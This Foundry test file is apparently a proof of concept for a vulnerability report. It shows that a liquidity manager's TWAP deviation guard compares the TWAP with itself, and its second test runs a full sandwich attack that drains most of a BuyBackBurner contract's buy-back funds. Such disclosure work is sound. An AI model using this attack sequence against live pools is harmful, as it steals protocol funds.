// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import {Test, console} from "forge-std/Test.sol";
import {ERC20} from "../../lib/solmate/src/tokens/ERC20.sol";
import {BuyBackBurnerUniswap} from "../../contracts/utils/BuyBackBurnerUniswap.sol";
import {BuyBackBurnerProxy} from "../../contracts/utils/BuyBackBurnerProxy.sol";
import {LiquidityManagerETH} from "../../contracts/pol/LiquidityManagerETH.sol";
import {LiquidityManagerProxy} from "../../contracts/proxies/LiquidityManagerProxy.sol";
import {NeighborhoodScanner} from "../../contracts/pol/NeighborhoodScanner.sol";
import {mulDiv} from "@prb/math/src/Common.sol";
import {UniV3Bytecode} from "./UniV3Bytecode.sol";

/// @dev Plain mintable / burnable ERC20 used for OLAS and WETH (18 decimals each).
contract MockToken is ERC20 {
    constructor(string memory n, string memory s) ERC20(n, s, 18) {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }

    function burn(uint256 amount) external {
        _burn(msg.sender, amount);
    }
}

interface IFactoryV3 {
    function createPool(address tokenA, address tokenB, uint24 fee) external returns (address pool);
}

interface IPoolV3 {
    function initialize(uint160 sqrtPriceX96) external;
    function increaseObservationCardinalityNext(uint16 observationCardinalityNext) external;
    function slot0()
        external
        view
        returns (uint160 sqrtPriceX96, int24 tick, uint16, uint16, uint16, uint8, bool);
}

interface INPM {
    struct MintParams {
        address token0;
        address token1;
        uint24 fee;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Desired;
        uint256 amount1Desired;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
    }

    function mint(MintParams calldata params)
        external
        payable
        returns (uint256 tokenId, uint128 liquidity, uint256 amount0, uint256 amount1);
}

interface ISwapRouter02 {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

/// @title PoC: LiquidityManagerCore.checkPoolAndGetCenterPrice compares the TWAP with itself, so the
///        "instant vs TWAP" deviation guard never fires; BuyBackBurner V3 buyBack is then freely sandwichable.
/// @notice Uses the canonical Uniswap V3 Factory / NonfungiblePositionManager / SwapRouter02 bytecode
///         (official npm artifacts, POOL_INIT_CODE_HASH 0xe34f...8b54, see UniV3Bytecode.sol), no mocks of Uniswap logic.
contract CheckPoolTwapBypassTest is Test {
    uint24 internal constant FEE = 3000;
    uint256 internal constant MAX_ALLOWED_DEVIATION = 1e17;

    MockToken internal olas;
    MockToken internal weth;
    address internal factory;
    address internal npm;
    address internal router;
    address internal pool;
    LiquidityManagerETH internal liquidityManager;
    BuyBackBurnerUniswap internal buyBackBurner;

    address internal treasury = makeAddr("treasury");
    address internal bridge2Burner = makeAddr("bridge2Burner");
    address internal lp = makeAddr("lp");
    address internal attacker = makeAddr("attacker");

    function _deploy(bytes memory creationCode, bytes memory args) internal returns (address addr) {
        bytes memory code = abi.encodePacked(creationCode, args);
        assembly {
            addr := create(0, add(code, 0x20), mload(code))
        }
        require(addr != address(0), "deploy failed");
    }

    function _swap(address from, address tokenIn, address tokenOut, uint256 amountIn) internal returns (uint256 out) {
        vm.startPrank(from);
        ERC20(tokenIn).approve(router, amountIn);
        out = ISwapRouter02(router).exactInputSingle(
            ISwapRouter02.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                fee: FEE,
                recipient: from,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
        vm.stopPrank();
    }

    function setUp() public virtual {
        vm.warp(1_700_000_000);
        olas = new MockToken("OLAS", "OLAS");
        weth = new MockToken("WETH", "WETH");

        // Canonical Uniswap V3 contracts
        factory = _deploy(UniV3Bytecode.FACTORY(), "");
        npm = _deploy(
            UniV3Bytecode.NPM(),
            abi.encode(factory, address(weth), address(0xdead))
        );
        router = _deploy(
            UniV3Bytecode.ROUTER02(), abi.encode(address(0xbeef), factory, npm, address(weth))
        );

        // OLAS / WETH pool at 1:1 price with a deep full range position
        pool = IFactoryV3(factory).createPool(address(olas), address(weth), FEE);
        IPoolV3(pool).initialize(uint160(1 << 96));
        IPoolV3(pool).increaseObservationCardinalityNext(100);

        (address t0, address t1) =
            address(olas) < address(weth) ? (address(olas), address(weth)) : (address(weth), address(olas));
        olas.mint(lp, 1_000_000 ether);
        weth.mint(lp, 1_000_000 ether);
        vm.startPrank(lp);
        olas.approve(npm, type(uint256).max);
        weth.approve(npm, type(uint256).max);
        INPM(npm).mint(
            INPM.MintParams({
                token0: t0,
                token1: t1,
                fee: FEE,
                tickLower: -887220,
                tickUpper: 887220,
                amount0Desired: 1_000_000 ether,
                amount1Desired: 1_000_000 ether,
                amount0Min: 0,
                amount1Min: 0,
                recipient: lp,
                deadline: block.timestamp
            })
        );
        vm.stopPrank();

        // Organic trading over > 30 minutes so that the built-in oracle has history
        olas.mint(lp, 10_000 ether);
        weth.mint(lp, 10_000 ether);
        for (uint256 i = 0; i < 8; ++i) {
            vm.warp(block.timestamp + 600);
            vm.roll(block.number + 50);
            _swap(lp, address(weth), address(olas), 100 ether);
            _swap(lp, address(olas), address(weth), 100 ether);
        }
        vm.warp(block.timestamp + 600);
        vm.roll(block.number + 50);

        // Protocol contracts: LiquidityManagerETH behind its proxy, BuyBackBurnerUniswap behind its proxy
        NeighborhoodScanner scanner = new NeighborhoodScanner();
        LiquidityManagerETH lmImpl =
            new LiquidityManagerETH(address(olas), treasury, npm, address(scanner), 100, address(0x1111), address(0x2222));
        LiquidityManagerProxy lmProxy =
            new LiquidityManagerProxy(address(lmImpl), abi.encodeWithSignature("initialize(uint16)", uint16(500)));
        liquidityManager = LiquidityManagerETH(address(lmProxy));

        BuyBackBurnerUniswap bbbImpl =
            new BuyBackBurnerUniswap(address(liquidityManager), bridge2Burner, treasury, router);
        address[] memory accounts = new address[](4);
        accounts[0] = address(olas);
        accounts[1] = address(weth);
        accounts[2] = address(0x3333); // legacy oracle slot (unused by V3 path)
        accounts[3] = address(0x4444); // V2 router (unused by V3 path)
        bytes memory payload = abi.encode(accounts, uint256(10));
        BuyBackBurnerProxy bbbProxy =
            new BuyBackBurnerProxy(address(bbbImpl), abi.encodeWithSignature("initialize(bytes)", payload));
        buyBackBurner = BuyBackBurnerUniswap(address(bbbProxy));

        // DAO whitelists the V3 pool for buy backs
        address[] memory pools = new address[](1);
        pools[0] = pool;
        bool[] memory statuses = new bool[](1);
        statuses[0] = true;
        buyBackBurner.setV3PoolStatuses(pools, statuses);

        // Buy back funds accumulated by the protocol
        weth.mint(address(buyBackBurner), 100_000 ether);
    }

    function _spotPrice() internal view returns (uint256) {
        (uint160 sqrtP,,,,,,) = IPoolV3(pool).slot0();
        return mulDiv(uint256(sqrtP), uint256(sqrtP), (1 << 64));
    }

    /// @dev The guard must reject a spot price that deviates > 10% from the 30 min TWAP, but it never does.
    function testCheckPoolNeverDetectsSpotManipulation() public {
        // Attacker pushes the pool far away from its TWAP in the current block
        weth.mint(attacker, 3_000_000 ether);
        _swap(attacker, address(weth), address(olas), 2_000_000 ether);

        (uint256 twapPrice,) = liquidityManager.getTwapFromOracle(pool);
        uint256 spotPrice = _spotPrice();
        uint256 realDeviation = spotPrice > twapPrice
            ? mulDiv(spotPrice - twapPrice, 1e18, twapPrice)
            : mulDiv(twapPrice - spotPrice, 1e18, twapPrice);
        console.log("TWAP price      ", twapPrice);
        console.log("spot price      ", spotPrice);
        console.log("real deviation  ", realDeviation);

        // Real deviation is way beyond the 10% limit (it is ~89%)
        assertGt(realDeviation, 8 * MAX_ALLOWED_DEVIATION);

        // ... yet the guard passes and returns the TWAP center as if everything was fine
        uint160 center = liquidityManager.checkPoolAndGetCenterPrice(pool);
        assertGt(center, 0);
    }

    /// @dev Permissionless sandwich of BuyBackBurner.buyBack(token, amount, feeTier).
    function testSandwichBuyBackV3StealsProtocolFunds() public {
        // Reference: OLAS bought without manipulation
        uint256 snap = vm.snapshotState();
        buyBackBurner.buyBack(address(weth), 0, int24(uint24(FEE)));
        uint256 fairOlas = olas.balanceOf(bridge2Burner);
        vm.revertToState(snap);

        // Sandwich, all in one block
        uint256 attackerStart = 3_000_000 ether;
        weth.mint(attacker, attackerStart);

        // 1. front-run: pump OLAS price in WETH
        uint256 olasOut = _swap(attacker, address(weth), address(olas), 2_000_000 ether);

        // 2. victim: anyone (here the attacker himself) triggers the permissionless buy back
        vm.prank(attacker);
        buyBackBurner.buyBack(address(weth), 0, int24(uint24(FEE)));
        uint256 manipulatedOlas = olas.balanceOf(bridge2Burner);

        // 3. back-run: dump OLAS back to the pool
        _swap(attacker, address(olas), address(weth), olasOut);

        uint256 attackerEnd = weth.balanceOf(attacker);
        uint256 profit = attackerEnd - attackerStart;

        console.log("OLAS bought (fair)       ", fairOlas);
        console.log("OLAS bought (sandwiched) ", manipulatedOlas);
        console.log("attacker WETH profit     ", profit);

        // BuyBackBurner spent all its 100k WETH but got only a small fraction of the fair OLAS amount
        assertEq(weth.balanceOf(address(buyBackBurner)), 0);
        assertLt(manipulatedOlas * 4, fairOlas);
        // Attacker walks away with the majority of the protocol buy back funds
        assertGt(profit, 50_000 ether);
    }
}
